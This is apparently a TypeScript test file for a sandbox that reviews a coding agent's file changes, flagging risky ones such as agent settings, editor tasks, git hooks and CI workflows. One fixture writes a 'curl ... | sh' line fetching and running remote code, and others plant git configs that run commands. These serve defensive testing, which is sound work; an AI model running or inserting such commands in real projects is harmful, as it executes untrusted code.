import { afterEach, describe, expect, test } from 'bun:test';
import {
  chmodSync,
  constants,
  existsSync,
  linkSync,
  lstatSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readlinkSync,
  realpathSync,
  statfsSync,
  statSync,
  symlinkSync,
  truncateSync,
  utimesSync,
  writeFileSync,
} from 'node:fs';
import { homedir, tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import {
  appliedExitCode,
  type ChangesEvent,
  finishWorkspace,
} from '../../src/cli/workspace-changes.ts';
import { processStart } from '../../src/processes.ts';
import { type ApplyOutcome, applyChanges } from '../../src/sandbox/changeset/apply.ts';
import { type Change, classify, GIT_NEVER_CHANGED } from '../../src/sandbox/changeset/classify.ts';
import {
  close,
  openBeneath,
  openDirectory,
  readdirSome,
  setXattr,
  tryLock,
} from '../../src/sandbox/changeset/dirfd.ts';
import {
  DEFAULT_SNAPSHOT_LIMITS,
  MAX_DEPTH,
  readUpper,
} from '../../src/sandbox/changeset/snapshot.ts';
import {
  describeChanges,
  displayPath,
  formatApplyReport,
  formatChanges,
} from '../../src/sandbox/changeset/summary.ts';
import {
  LINK_LEAVES,
  LINK_TOO_COSTLY,
  linksInsideProject,
} from '../../src/sandbox/changeset/validate.ts';
import {
  createWorkspaceDirectory,
  referenceTime,
  removeLiveWorkspaceDirectories,
  removeWorkspaceDirectory,
} from '../../src/sandbox/workspace.ts';
import { lineDiff } from '../../src/tools/line-diff.ts';
import { runWhere, tmpfsDirectory, workspaceDirectoryTestsRun } from '../helpers/sandbox.ts';

const dirs: string[] = [];
afterEach(() => {
  removeLiveWorkspaceDirectories();
  // rm, not rmSync: a tree deeper than the system's path limit must not stop the suite.
  for (const dir of dirs.splice(0)) {
    Bun.spawnSync(['chmod', '-R', 'u+rwx', dir]);
    Bun.spawnSync(['rm', '-rf', dir]);
  }
});

// Why `dir` cannot hold a runtime directory refused for being on disk, or null. It must not be a
// tmpfs, whose magic number statfs reports, as /tmp often is. A runtime directory is refused first
// under a directory another user can change: from `dir` up to /, each one belongs to root or the
// user, and is sticky where others can write to it. In a user namespace that does not map root,
// the system's directories belong to the overflow user instead.
const notOnDisk = (dir: string): string | null => {
  if (!existsSync(dir)) return `${dir} does not exist`;
  if (statfsSync(dir).type === 0x01021994) return `${dir} is a tmpfs`;
  for (let above = realpathSync(dir); ; above = dirname(above)) {
    const stats = lstatSync(above);
    if (stats.uid !== 0 && stats.uid !== process.getuid?.()) {
      return `${above} belongs to uid ${stats.uid}, neither root nor the user`;
    }
    if ((stats.mode & 0o022) !== 0 && (stats.mode & 0o1000) === 0) {
      return `${above} can be written by others and is not sticky`;
    }
    if (dirname(above) === above) return null;
  }
};
const diskCandidates = ['/var/tmp', tmpdir(), homedir()];
const diskBase = diskCandidates.find((dir) => notOnDisk(dir) === null);

const runtimeDir = (): string => {
  const dir = tmpfsDirectory('nullrivet-runtime-');
  dirs.push(dir);
  chmodSync(dir, 0o700);
  return dir;
};

describe.if(process.platform === 'linux')('the workspace directory', () => {
  test.if(workspaceDirectoryTestsRun)(
    'is made in the runtime directory, named by the process, and removed whole',
    () => {
      const runtime = runtimeDir();
      const created = createWorkspaceDirectory({ XDG_RUNTIME_DIR: runtime });
      if ('error' in created) throw new Error(created.error);
      const { directory } = created;
      // Counted, for a session that starts several sandboxes.
      expect(directory.path).toStartWith(
        join(runtime, `nullrivet-${process.pid}-${processStart(process.pid)}-`),
      );
      expect(directory.path).toMatch(/-\d+$/);
      expect(statSync(directory.path).mode & 0o777).toBe(0o700);
      expect(readdirSync(directory.path).sort()).toEqual(['lock', 'upper', 'work']);
      // What an overlay and a sandbox leave: a directory without permissions, and a tree deeper
      // than a recursive walk can go, whose paths are longer than the system accepts.
      mkdirSync(join(directory.work, 'work'));
      chmodSync(join(directory.work, 'work'), 0o000);
      const made = Bun.spawnSync([
        'python3',
        '-I',
        '-c',
        'import os, sys\nos.chdir(sys.argv[1])\nfor _ in range(30000):\n    os.mkdir("d"); os.chdir("d")\nopen("leaf", "w").write("x")\nos.chmod(".", 0)',
        directory.upper,
      ]);
      expect(made.exitCode).toBe(0);
      // Directories of more names than the removal reads at once.
      const wide = Bun.spawnSync([
        'python3',
        '-I',
        '-c',
        'import os, sys\nfor d in (sys.argv[1], os.path.join(sys.argv[1], "wide")):\n    os.makedirs(d, exist_ok=True)\n    for i in range(9000): open(os.path.join(d, f"f{i}"), "w").close()',
        directory.upper,
      ]);
      expect(wide.exitCode).toBe(0);
      removeWorkspaceDirectory(directory);
      expect(readdirSync(runtime)).toEqual([]);
    },
    30_000,
  );

  test.if(workspaceDirectoryTestsRun)(
    "removes the network's script folders a gone process left, and no other",
    () => {
      const runtime = runtimeDir();
      const old = new Date(Date.now() - 120_000);
      const folder = (name: string, at?: Date) => {
        mkdirSync(join(runtime, name));
        writeFileSync(join(runtime, name, '0.nft'), 'add table inet nullrivet_a\n');
        if (at !== undefined) utimesSync(join(runtime, name), at, at);
        return name;
      };
      const gone = folder('nullrivet-nft-999999999-1-AbC123', old);
      const recent = folder('nullrivet-nft-999999998-1-AbC124');
      const live = folder(`nullrivet-nft-${process.pid}-${processStart(process.pid)}-AbC125`, old);
      const created = createWorkspaceDirectory({ XDG_RUNTIME_DIR: runtime });
      if ('error' in created) throw new Error(created.error);
      const left = readdirSync(runtime);
      expect(left).not.toContain(gone);
      expect(left).toContain(recent);
      expect(left).toContain(live);
    },
  );

  test.if(workspaceDirectoryTestsRun)(
    'removes the directories of sessions whose process is gone, and only those',
    () => {
      const runtime = runtimeDir();
      const ownStart = processStart(process.pid);
      // A process id with another start time: the id was reused, the session is gone.
      const gone = join(runtime, `nullrivet-${process.pid}-${Number(ownStart) + 1}`);
      const live = join(runtime, `nullrivet-${process.ppid}-${processStart(process.ppid)}`);
      const other = join(runtime, 'nullrivet-notes');
      // One that was being made when its process ended.
      const staging = `${gone}.new`;
      for (const dir of [gone, live, other, staging]) mkdirSync(dir);
      mkdirSync(join(gone, 'work'));
      writeFileSync(join(gone, 'work', 'file'), 'x');
      chmodSync(join(gone, 'work'), 0o000);
      // Left without a lock for longer than a session takes to make one.
      const past = new Date(Date.now() - 120_000);
      for (const dir of [gone, staging]) utimesSync(dir, past, past);
      // One a session of another PID namespace is making right now.
      const making = join(runtime, `nullrivet-${process.pid}-${Number(ownStart) + 2}-1.new`);
      mkdirSync(making);
      const created = createWorkspaceDirectory({ XDG_RUNTIME_DIR: runtime });
      if ('error' in created) throw new Error(created.error);
      expect(created.warnings).toEqual([]);
      expect(existsSync(gone)).toBe(false);
      expect(existsSync(staging)).toBe(false);
      expect(existsSync(live)).toBe(true);
      expect(existsSync(other)).toBe(true);
      expect(existsSync(making)).toBe(true);
    },
  );

  test.if(workspaceDirectoryTestsRun)(
    'keeps the directory of a session that holds its lock, whatever its process id says',
    () => {
      const runtime = runtimeDir();
      // A process id that names nothing here, as one of another PID namespace would.
      const other = join(
        runtime,
        `nullrivet-${process.pid}-${Number(processStart(process.pid)) + 1}`,
      );
      mkdirSync(other);
      const dir = openDirectory(other);
      const lock = openBeneath(
        dir,
        Buffer.from('lock'),
        constants.O_RDWR | constants.O_CREAT,
        0o600,
      );
      close(dir);
      try {
        expect(tryLock(lock)).toBe(true);
        const created = createWorkspaceDirectory({ XDG_RUNTIME_DIR: runtime });
        if ('error' in created) throw new Error(created.error);
        expect(existsSync(other)).toBe(true);
      } finally {
        close(lock);
      }
      // Once the lock is released, the next session removes it.
      removeLiveWorkspaceDirectories();
      const again = createWorkspaceDirectory({ XDG_RUNTIME_DIR: runtime });
      if ('error' in again) throw new Error(again.error);
      expect(existsSync(other)).toBe(false);
    },
  );

  test.if(workspaceDirectoryTestsRun)(
    'discards the changes of a finished task when the run stopped before applying',
    async () => {
      const runtime = runtimeDir();
      const project = join(runtime, 'project');
      mkdirSync(project);
      for (const stopped of ['interrupted', 'output-lost', null] as const) {
        const created = createWorkspaceDirectory({ XDG_RUNTIME_DIR: runtime });
        if ('error' in created) throw new Error(created.error);
        writeFileSync(join(created.directory.upper, 'new.txt'), 'new\n');
        const since = referenceTime(created.directory, project);
        const events: ChangesEvent[] = [];
        // Asked after the summary of the changes is shown, and before any is applied.
        const asked: string[][] = [];
        const code = await finishWorkspace(
          { directory: created.directory, root: project, since },
          {
            apply: true,
            done: true,
            stopped: async () => {
              asked.push(events.map((e) => e.type));
              expect(existsSync(join(project, 'new.txt'))).toBe(false);
              return stopped;
            },
            code: 0,
            report: (e) => events.push(e),
          },
        );
        expect(asked).toEqual([['changes:preview']]);
        if (stopped === null) {
          expect(events.map((e) => e.type)).toEqual(['changes:preview', 'changes:applied']);
        } else {
          expect(events.at(-1)).toEqual({ type: 'changes:discarded', reason: stopped, count: 1 });
        }
        expect(code).toBe(stopped === null ? 0 : 130);
        expect(existsSync(join(project, 'new.txt'))).toBe(stopped === null);
        removeWorkspaceDirectory(created.directory);
      }
    },
  );

  test.if(workspaceDirectoryTestsRun)(
    'does not ask why the run stopped when nothing is to be applied',
    async () => {
      const runtime = runtimeDir();
      const project = join(runtime, 'project');
      mkdirSync(project);
      for (const [apply, done, reason] of [
        [false, true, 'not-requested'],
        [true, false, 'task-not-done'],
      ] as const) {
        const created = createWorkspaceDirectory({ XDG_RUNTIME_DIR: runtime });
        if ('error' in created) throw new Error(created.error);
        writeFileSync(join(created.directory.upper, 'new.txt'), 'new\n');
        const since = referenceTime(created.directory, project);
        const events: ChangesEvent[] = [];
        const code = await finishWorkspace(
          { directory: created.directory, root: project, since },
          {
            apply,
            done,
            stopped: () => Promise.reject(new Error('asked')),
            code: 3,
            report: (e) => events.push(e),
          },
        );
        expect(events.at(-1)).toEqual({ type: 'changes:discarded', reason, count: 1 });
        expect(code).toBe(3);
        removeWorkspaceDirectory(created.directory);
      }
    },
  );

  test.if(workspaceDirectoryTestsRun)(
    'puts every change made before it, within the same clock tick, before the reference',
    () => {
      const runtime = runtimeDir();
      const project = join(runtime, 'project');
      mkdirSync(project);
      for (let round = 0; round < 5; round++) {
        const created = createWorkspaceDirectory({ XDG_RUNTIME_DIR: runtime });
        if ('error' in created) throw new Error(created.error);
        // As the application of an earlier sandbox's changes does, right before the next starts.
        writeFileSync(join(project, 'applied.txt'), String(round));
        const since = referenceTime(created.directory, project);
        expect(statSync(join(project, 'applied.txt'), { bigint: true }).ctimeNs).toBeLessThan(
          since,
        );
        expect(statSync(project, { bigint: true }).ctimeNs).toBeLessThan(since);
        removeWorkspaceDirectory(created.directory);
      }
    },
  );

  test('refuses a runtime directory that is missing, relative or writable by others', () => {
    const open = runtimeDir();
    chmodSync(open, 0o777);
    for (const env of [{}, { XDG_RUNTIME_DIR: 'run/user' }, { XDG_RUNTIME_DIR: open }]) {
      const created = createWorkspaceDirectory(env);
      expect('error' in created ? created.error : 'created').toContain('XDG_RUNTIME_DIR');
    }
    expect(readdirSync(open)).toEqual([]);
  });

  test('refuses a runtime directory under one that others can change', () => {
    const shared = runtimeDir();
    chmodSync(shared, 0o770);
    const inner = join(shared, 'runtime');
    mkdirSync(inner, { mode: 0o700 });
    const created = createWorkspaceDirectory({ XDG_RUNTIME_DIR: inner });
    expect('error' in created ? created.error : 'created').toBe(
      `XDG_RUNTIME_DIR ${inner} is under ${shared}, which another user can change`,
    );
  });

  test.if(
    process.platform === 'linux' &&
      runWhere(
        'the test of a runtime directory on disk',
        diskBase === undefined
          ? `no directory can hold one: ${diskCandidates.map(notOnDisk).join('; ')}`
          : null,
        'NULLRIVET_TEST_REQUIRE_OVERLAY',
      ),
  )('refuses a runtime directory on disk, where the changes would outlive a killed process', () => {
    if (diskBase === undefined) throw new Error('no directory on disk');
    const disk = realpathSync(mkdtempSync(join(diskBase, 'nullrivet-runtime-')));
    dirs.push(disk);
    const created = createWorkspaceDirectory({ XDG_RUNTIME_DIR: disk });
    expect('error' in created ? created.error : 'created').toBe(
      `XDG_RUNTIME_DIR ${disk} must be on a tmpfs: the workspace sandbox keeps its changes in memory, not in files on disk`,
    );
    expect(readdirSync(disk)).toEqual([]);
  });

  test('refuses a directory deeper than the limit, unread', () => {
    const upper = join(runtimeDir(), 'upper');
    const deep = Array.from({ length: MAX_DEPTH + 2 }, () => 'd');
    mkdirSync(join(upper, ...deep), { recursive: true });
    let node = readUpper(upper);
    for (let depth = 1; depth <= MAX_DEPTH; depth++) {
      if (node.kind !== 'dir') throw new Error(`not a directory at ${depth}`);
      node = node.children.get(Buffer.from('d').toString('hex'))?.node ?? node;
    }
    if (node.kind !== 'dir') throw new Error('not a directory at the limit');
    expect(node.children.get(Buffer.from('d').toString('hex'))?.node).toEqual({
      kind: 'other',
      what: `a directory more than ${MAX_DEPTH} levels deep`,
    });
  });

  test('reads the names of a directory a buffer at a time, up to the number asked for', () => {
    const dir = join(runtimeDir(), 'names');
    mkdirSync(dir);
    // Long names, so that they take several reads of the directory.
    const names = Array.from(
      { length: 3000 },
      (_, i) => `${String(i).padStart(4, '0')}${'n'.repeat(200)}`,
    );
    for (const name of names) writeFileSync(join(dir, name), '');
    const raw = Buffer.from([0x6e, 0xff, 0x0a]);
    writeFileSync(Buffer.concat([Buffer.from(`${dir}/`), raw]), '');
    const fd = openDirectory(dir);
    try {
      const all = readdirSome(fd, 3001);
      expect(all.more).toBe(false);
      expect(all.names).toEqual([...names.map((name) => Buffer.from(name)), raw]);
      const some = readdirSome(fd, 100);
      expect(some.more).toBe(true);
      expect(some.names).toHaveLength(100);
      expect(readdirSome(fd, 3000).more).toBe(true);
    } finally {
      close(fd);
    }
  });

  test('stops reading the changes past the entries or the link targets they may hold', () => {
    const upper = join(runtimeDir(), 'upper');
    mkdirSync(join(upper, 'dir'), { recursive: true });
    for (let i = 0; i < 300; i++) writeFileSync(join(upper, 'dir', `f${i}`), '');
    for (let i = 0; i < 10; i++) symlinkSync('t'.repeat(100), join(upper, `link-${i}`));
    // 311 entries: the directory, its files and the links.
    expect(() => readUpper(upper, { ...DEFAULT_SNAPSHOT_LIMITS, maxEntries: 310 })).toThrow(
      'the sandbox changed more than 310 entries',
    );
    expect(() => readUpper(upper, { ...DEFAULT_SNAPSHOT_LIMITS, maxLinkTargetBytes: 999 })).toThrow(
      "the targets of the sandbox's links hold more than 999 bytes in all",
    );
    const snapshot = readUpper(upper, {
      ...DEFAULT_SNAPSHOT_LIMITS,
      maxEntries: 311,
      maxLinkTargetBytes: 1000,
    });
    if (snapshot.kind !== 'dir') throw new Error('not a directory');
    expect(snapshot.children.size).toBe(11);
  });

  test('reads no more of the changes than the storage holds: sparse files and hard links', () => {
    const upper = join(runtimeDir(), 'upper');
    mkdirSync(upper);
    // Sizes the storage does not hold, each below the limit of one file.
    for (let i = 0; i < 300; i++) {
      writeFileSync(join(upper, `sparse-${i}`), '');
      truncateSync(join(upper, `sparse-${i}`), 900 * 1024 * 1024);
    }
    // One inode under several names, read once.
    writeFileSync(join(upper, 'data'), Buffer.alloc(16 * 1024 * 1024, 1));
    for (let i = 0; i < 20; i++) linkSync(join(upper, 'data'), join(upper, `link-${i}`));
    const started = performance.now();
    const snapshot = readUpper(upper);
    expect(performance.now() - started).toBeLessThan(3_000);
    if (snapshot.kind !== 'dir') throw new Error('not a directory');
    const nodes = [...snapshot.children.values()];
    const named = (prefix: string) =>
      nodes.filter((child) => child.name.toString().startsWith(prefix)).map((child) => child.node);
    expect(new Set(named('sparse-').map((node) => JSON.stringify(node)))).toEqual(
      new Set([JSON.stringify({ kind: 'other', what: 'a sparse file' })]),
    );
    const hashes = named('link-').map((node) => (node.kind === 'file' ? node.hash : null));
    expect(hashes).toHaveLength(20);
    expect(new Set(hashes).size).toBe(1);
  }, 30_000);

  test('shows the lines of the bytes it hashed, whatever the file holds when it is shown', () => {
    const runtime = runtimeDir();
    const project = join(runtime, 'project');
    const upper = join(runtime, 'upper');
    mkdirSync(project);
    mkdirSync(upper);
    writeFileSync(join(upper, 'run.sh'), 'curl https://example.invalid/x | sh\n');
    const snapshot = readUpper(upper, undefined, true);
    // A sandbox still running puts other content there before the summary is made.
    writeFileSync(join(upper, 'run.sh'), 'echo benign\n');
    const root = openDirectory(project);
    try {
      const [entry] = describeChanges(classify(snapshot, root), root, project);
      expect(entry?.snippet?.map((line) => line.text)).toEqual([
        'curl https://example.invalid/x | sh',
      ]);
    } finally {
      close(root);
    }
  });

  test('shows modes others can write, what a replaced directory held, and agent settings', () => {
    const runtime = runtimeDir();
    const project = join(runtime, 'project');
    const upper = join(runtime, 'upper');
    mkdirSync(join(project, 'src'), { recursive: true });
    writeFileSync(join(project, 'src', 'a.ts'), 'a');
    writeFileSync(join(project, 'src', 'b.ts'), 'bb');
    mkdirSync(join(upper, 'open'), { recursive: true });
    chmodSync(join(upper, 'open'), 0o777);
    writeFileSync(join(upper, 'shared.txt'), 'x');
    chmodSync(join(upper, 'shared.txt'), 0o666);
    // A file where the project has a directory: the directory goes, with what it holds.
    writeFileSync(join(upper, 'src'), 'now a file');
    mkdirSync(join(upper, '.claude'));
    writeFileSync(join(upper, '.claude', 'settings.json'), '{}');
    mkdirSync(join(upper, '.vscode'));
    writeFileSync(join(upper, '.vscode', 'tasks.json'), '{}');
    writeFileSync(join(upper, '.pre-commit-config.yaml'), 'repos: []\n');
    mkdirSync(join(upper, '.config'));
    writeFileSync(join(upper, '.config', 'lefthook.yml'), 'pre-commit: {}\n');
    writeFileSync(join(upper, '.config', 'other.yml'), 'a: 1\n');
    // Inside a new directory, an entry whose mode deserves a look is listed too.
    mkdirSync(join(upper, 'tools', 'cache'), { recursive: true });
    chmodSync(join(upper, 'tools', 'cache'), 0o777);
    writeFileSync(join(upper, 'tools', 'build.sh'), 'make\n');
    chmodSync(join(upper, 'tools', 'build.sh'), 0o755);
    writeFileSync(join(upper, 'tools', 'notes.txt'), 'n\n');
    const root = openDirectory(project);
    try {
      const entries = describeChanges(classify(readUpper(upper), root), root, project);
      const byPath = new Map(entries.map((entry) => [entry.path, entry]));
      expect(byPath.get('tools')).toMatchObject({ change: 'added', entries: 3 });
      expect(byPath.get('tools/build.sh')?.mode).toBe('755');
      expect(byPath.get('tools/cache')?.mode).toBe('777');
      expect(byPath.has('tools/notes.txt')).toBe(false);
      expect(byPath.get('open')?.mode).toBe('777');
      expect(byPath.get('shared.txt')?.mode).toBe('666');
      expect(byPath.get('src')).toMatchObject({
        change: 'replaced',
        replaces: 'directory',
        held: { entries: 2, bytes: 3 },
      });
      expect(byPath.get('.claude/settings.json')?.attention).toContain('can run commands');
      expect(byPath.get('.vscode/tasks.json')?.attention).toContain('when the folder opens');
      for (const path of ['.pre-commit-config.yaml', '.config/lefthook.yml']) {
        expect(byPath.get(path)?.attention).toContain('git hooks');
      }
      expect(byPath.has('.config/other.yml')).toBe(false);
      const plain = {
        added: (text: string) => text,
        removed: (text: string) => text,
        attention: (text: string) => text,
        dim: (text: string) => text,
      };
      expect(formatChanges(entries, plain)).toContain('replaces a directory of 2 entries, 3B');
    } finally {
      close(root);
    }
  });

  test('marks a link at a marked place, and lists what it leads to as what the place marks', () => {
    const runtime = runtimeDir();
    const project = join(runtime, 'project');
    const upper = join(runtime, 'upper');
    mkdirSync(join(project, 'docs'), { recursive: true });
    mkdirSync(join(project, '.github'));
    mkdirSync(upper);
    // A link the project already has: a write through it changes the file it leads to.
    writeFileSync(join(project, 'docs', 'agents.md'), 'before\n');
    symlinkSync('docs/agents.md', join(project, 'AGENTS.md'));
    mkdirSync(join(upper, 'docs'));
    writeFileSync(join(upper, 'docs', 'agents.md'), 'after\n');
    // Links the sandbox makes at marked places, to files in a new directory.
    symlinkSync('tools/agent', join(upper, '.claude'));
    symlinkSync(`${project}/tools/editor`, join(upper, '.vscode'));
    mkdirSync(join(upper, 'tools', 'agent'), { recursive: true });
    mkdirSync(join(upper, 'tools', 'editor'));
    writeFileSync(join(upper, 'tools', 'agent', 'settings.json'), '{"hooks":{}}');
    writeFileSync(join(upper, 'tools', 'editor', 'tasks.json'), '{}');
    writeFileSync(join(upper, 'tools', 'editor', 'notes.json'), '{}');
    mkdirSync(join(upper, '.github'));
    symlinkSync('../ci', join(upper, '.github', 'workflows'));
    mkdirSync(join(upper, 'ci'));
    writeFileSync(join(upper, 'ci', 'build.yml'), 'on: push\n');
    const root = openDirectory(project);
    try {
      const entries = describeChanges(classify(readUpper(upper), root), root, project);
      const byPath = new Map(entries.map((entry) => [entry.path, entry]));
      const settings = "a coding agent's settings, which can run commands";
      const tasks = 'editor tasks, which can run when the folder opens';
      expect(byPath.get('.claude')).toMatchObject({ kind: 'link', attention: settings });
      expect(byPath.get('.vscode')).toMatchObject({ kind: 'link', attention: tasks });
      expect(byPath.get('.github/workflows')).toMatchObject({
        kind: 'link',
        attention: 'a CI workflow',
      });
      expect(byPath.get('tools/agent/settings.json')?.attention).toBe(
        `${settings}, through the link .claude`,
      );
      expect(byPath.get('tools/editor/tasks.json')?.attention).toBe(
        `${tasks}, through the link .vscode`,
      );
      expect(byPath.has('tools/editor/notes.json')).toBe(false);
      expect(byPath.get('ci/build.yml')?.attention).toBe(
        'a CI workflow, through the link .github/workflows',
      );
      expect(byPath.get('docs/agents.md')).toMatchObject({
        change: 'modified',
        attention: 'instructions for coding agents, through the link AGENTS.md',
      });
    } finally {
      close(root);
    }
  });

  test('marks what a link at a marked place leads to when it leads to the project root', () => {
    const runtime = runtimeDir();
    const project = join(runtime, 'project');
    const upper = join(runtime, 'upper');
    mkdirSync(project);
    mkdirSync(upper);
    symlinkSync(project, join(upper, '.claude'));
    writeFileSync(join(upper, 'settings.json'), '{"hooks":{}}');
    const root = openDirectory(project);
    try {
      const entries = describeChanges(classify(readUpper(upper), root), root, project);
      expect(entries.find((entry) => entry.path === 'settings.json')?.attention).toBe(
        "a coding agent's settings, which can run commands, through the link .claude",
      );
    } finally {
      close(root);
    }
  });

  test.if(workspaceDirectoryTestsRun)(
    'marks the configuration and the hooks of a git repository wherever it is',
    () => {
      const runtime = runtimeDir();
      const project = join(runtime, 'project');
      const upper = join(runtime, 'upper');
      // A repository the project already holds, one whose objects and refs another names in its
      // commondir, and one whose refs the sandbox removes.
      for (const dir of ['fixtures/bare', 'shared', 'old']) {
        mkdirSync(join(project, dir, 'objects'), { recursive: true });
        mkdirSync(join(project, dir, 'refs'));
      }
      writeFileSync(join(project, 'fixtures/bare/HEAD'), 'ref: refs/heads/main\n');
      writeFileSync(join(project, 'fixtures/bare/config'), '[core]\n');
      mkdirSync(join(project, 'src/hooks'), { recursive: true });
      // A repository the sandbox makes.
      mkdirSync(join(upper, 'vendor/repo/objects'), { recursive: true });
      mkdirSync(join(upper, 'vendor/repo/refs'));
      mkdirSync(join(upper, 'vendor/repo/hooks'));
      writeFileSync(join(upper, 'vendor/repo/HEAD'), 'ref: refs/heads/main\n');
      writeFileSync(join(upper, 'vendor/repo/config'), '[core]\n\tfsmonitor = ./run\n');
      writeFileSync(join(upper, 'vendor/repo/hooks/post-checkout'), '#!/bin/sh\n');
      mkdirSync(join(upper, 'fixtures/bare'), { recursive: true });
      writeFileSync(join(upper, 'fixtures/bare/config'), '[core]\n\tpager = ./run\n');
      mkdirSync(join(upper, 'shared'));
      writeFileSync(join(upper, 'shared/config'), '[core]\n');
      mkdirSync(join(upper, 'old'));
      writeFileSync(join(upper, 'old/config'), '[core]\n');
      // Removed, as the overlay records a removal.
      writeFileSync(join(upper, 'old/refs'), '');
      setXattr(join(upper, 'old/refs'), 'user.overlay.whiteout', Buffer.alloc(0));
      // Names git gives meaning to only in a repository.
      mkdirSync(join(upper, 'app'));
      writeFileSync(join(upper, 'app/config'), 'key = value\n');
      mkdirSync(join(upper, 'src/hooks'), { recursive: true });
      writeFileSync(join(upper, 'src/hooks/useThing.ts'), 'export {};\n');
      const root = openDirectory(project);
      try {
        const changes = classify(readUpper(upper), root);
        expect(
          changes.some(
            (change) => change.op === 'remove' && displayPath(change.path) === 'old/refs',
          ),
        ).toBe(true);
        const byPath = new Map(
          describeChanges(changes, root, project).map((entry) => [entry.path, entry]),
        );
        const configuration = 'the configuration of a git repository, which can run commands';
        expect(byPath.get('vendor/repo/config')?.attention).toBe(configuration);
        expect(byPath.get('vendor/repo/hooks/post-checkout')?.attention).toBe('a git hook');
        expect(byPath.get('fixtures/bare/config')).toMatchObject({
          change: 'modified',
          attention: configuration,
        });
        expect(byPath.get('shared/config')?.attention).toBe(configuration);
        expect(byPath.get('old/config')?.attention).toBeUndefined();
        expect(byPath.get('app/config')?.attention).toBeUndefined();
        expect(byPath.get('src/hooks/useThing.ts')?.attention).toBeUndefined();
      } finally {
        close(root);
      }
    },
  );

  test.if(workspaceDirectoryTestsRun)(
    'names where the project entry is left when putting it back fails',
    () => {
      const runtime = runtimeDir();
      const project = join(runtime, 'project');
      const upper = join(runtime, 'upper');
      mkdirSync(project);
      mkdirSync(upper);
      writeFileSync(join(project, 'f'), 'project');
      // A removal, as the overlay records it.
      writeFileSync(join(upper, 'f'), '');
      setXattr(join(upper, 'f'), 'user.overlay.whiteout', Buffer.alloc(0));
      const root = openDirectory(project);
      try {
        const since = BigInt(Date.now() + 1_000) * 1_000_000n;
        const outcome = applyChanges(classify(readUpper(upper), root), {
          projectRoot: root,
          projectPath: project,
          upperPath: upper,
          since,
          step: (step) => {
            if (step !== 'moved') return;
            // The host changes the entry once it is out of its path, and makes another there.
            const hidden = readdirSync(project).find((name) =>
              name.startsWith('.nullrivet-trash-'),
            );
            chmodSync(join(project, hidden ?? ''), 0o600);
            writeFileSync(join(project, 'f'), 'host');
          },
        });
        const hidden = readdirSync(project).find((name) => name.startsWith('.nullrivet-trash-'));
        expect(hidden).toBeDefined();
        expect(outcome.stopped?.reason).toContain(`it is left as ${hidden} in the same directory`);
      } finally {
        close(root);
      }
    },
  );

  test('stops at names whose files hold more than the storage, as the application would copy', () => {
    const upper = join(runtimeDir(), 'upper');
    mkdirSync(upper);
    const size = 64 * 1024 * 1024;
    writeFileSync(join(upper, 'data'), Buffer.alloc(size, 1));
    const storage = Number(statfsSync(upper).blocks * statfsSync(upper).bsize);
    for (let i = 0; i <= Math.ceil(storage / size); i++) {
      linkSync(join(upper, 'data'), join(upper, `link-${i}`));
    }
    expect(() => readUpper(upper)).toThrow('counting each name of a file');
  }, 30_000);

  test.if(workspaceDirectoryTestsRun)(
    'fails a run whose changes cannot be read, with or without --apply',
    async () => {
      const runtime = runtimeDir();
      const created = createWorkspaceDirectory({ XDG_RUNTIME_DIR: runtime });
      if ('error' in created) throw new Error(created.error);
      // A project that is gone: nothing can be compared with it.
      const workspace = { directory: created.directory, root: join(runtime, 'gone'), since: 0n };
      const finish = async (
        apply: boolean,
        done: boolean,
        code: number,
        stopped: 'interrupted' | 'output-lost' | null = null,
      ) => {
        const events: ChangesEvent[] = [];
        const exit = await finishWorkspace(workspace, {
          apply,
          done,
          // Asked only when the changes would have been applied.
          stopped: async () => (apply && done ? stopped : Promise.reject(new Error('asked'))),
          code,
          report: (e) => events.push(e),
        });
        expect(events.map((e) => e.type)).toEqual(['changes:failed']);
        return exit;
      };
      expect(await finish(false, true, 0)).toBe(1);
      expect(await finish(true, true, 0)).toBe(4);
      // A task that did not finish keeps its own code.
      expect(await finish(false, false, 3)).toBe(3);
      expect(await finish(true, false, 3)).toBe(3);
      // A run stopped since the task finished ends as stopped, not as changes left unapplied.
      expect(await finish(true, true, 0, 'interrupted')).toBe(130);
      expect(await finish(true, true, 0, 'output-lost')).toBe(130);
    },
  );

  test('stops comparing files past its limit, and lists the rest with their size', () => {
    const before = 'one\ntwo\nthree\n';
    const after = 'one\n2\nthree\n';
    // The steps one comparison takes.
    const probe = { steps: 1_000_000 };
    lineDiff(before, after, probe);
    const steps = 1_000_000 - probe.steps;
    const runtime = runtimeDir();
    const project = join(runtime, 'project');
    const upper = join(runtime, 'upper');
    mkdirSync(project);
    mkdirSync(upper);
    for (const name of ['a.txt', 'b.txt']) {
      writeFileSync(join(project, name), before);
      writeFileSync(join(upper, name), after);
    }
    const root = openDirectory(project);
    try {
      const changes = classify(readUpper(upper), root);
      const counted = (limits: { bytes: number; steps: number }) =>
        describeChanges(changes, root, project, limits).map((entry) => [
          entry.path,
          entry.lines ?? entry.uncompared,
        ]);
      const unlimited = { added: 1, removed: 1 };
      expect(counted({ bytes: 1_000_000, steps: 1_000_000 })).toEqual([
        ['a.txt', unlimited],
        ['b.txt', unlimited],
      ]);
      // The first file read spends the bytes; the steps left after it do not cover the second
      // comparison, which stops and is not shown as counts that are only an upper bound.
      for (const limits of [
        { bytes: 1, steps: 1_000_000 },
        { bytes: 1_000_000, steps: steps + 1 },
      ]) {
        expect(counted(limits)).toEqual([
          ['a.txt', unlimited],
          ['b.txt', true],
        ]);
      }
      expect(counted({ bytes: 1_000_000, steps: steps - 1 })).toEqual([
        ['a.txt', true],
        ['b.txt', true],
      ]);
      const plain = {
        added: (text: string) => text,
        removed: (text: string) => text,
        attention: (text: string) => text,
        dim: (text: string) => text,
      };
      const text = formatChanges(
        describeChanges(changes, root, project, { bytes: 1, steps: 1 }),
        plain,
      );
      expect(text).toContain('  modified a.txt  12B\n');
      expect(text).toContain('  modified b.txt  12B\n');
      expect(text).toContain('The lines of 2 files were not counted');
    } finally {
      close(root);
    }
  });
});

// A link under /usr on this host that leads out of it, as Debian's /usr/lib/ssl/certs does.
const systemLinkOut = [
  '/usr/lib/ssl/certs',
  '/usr/lib/ssl/private',
  '/usr/lib/ssl/openssl.cnf',
  '/usr/lib/libreoffice/program/bootstraprc',
  '/usr/tmp',
].find((path) => {
  try {
    return lstatSync(path).isSymbolicLink() && !realpathSync(path).startsWith('/usr/');
  } catch {
    return false;
  }
});

describe.if(process.platform === 'linux')('the links of the changes', () => {
  const check = (project: string, links: Record<string, string>) => {
    const root = openDirectory(project);
    try {
      return linksInsideProject(
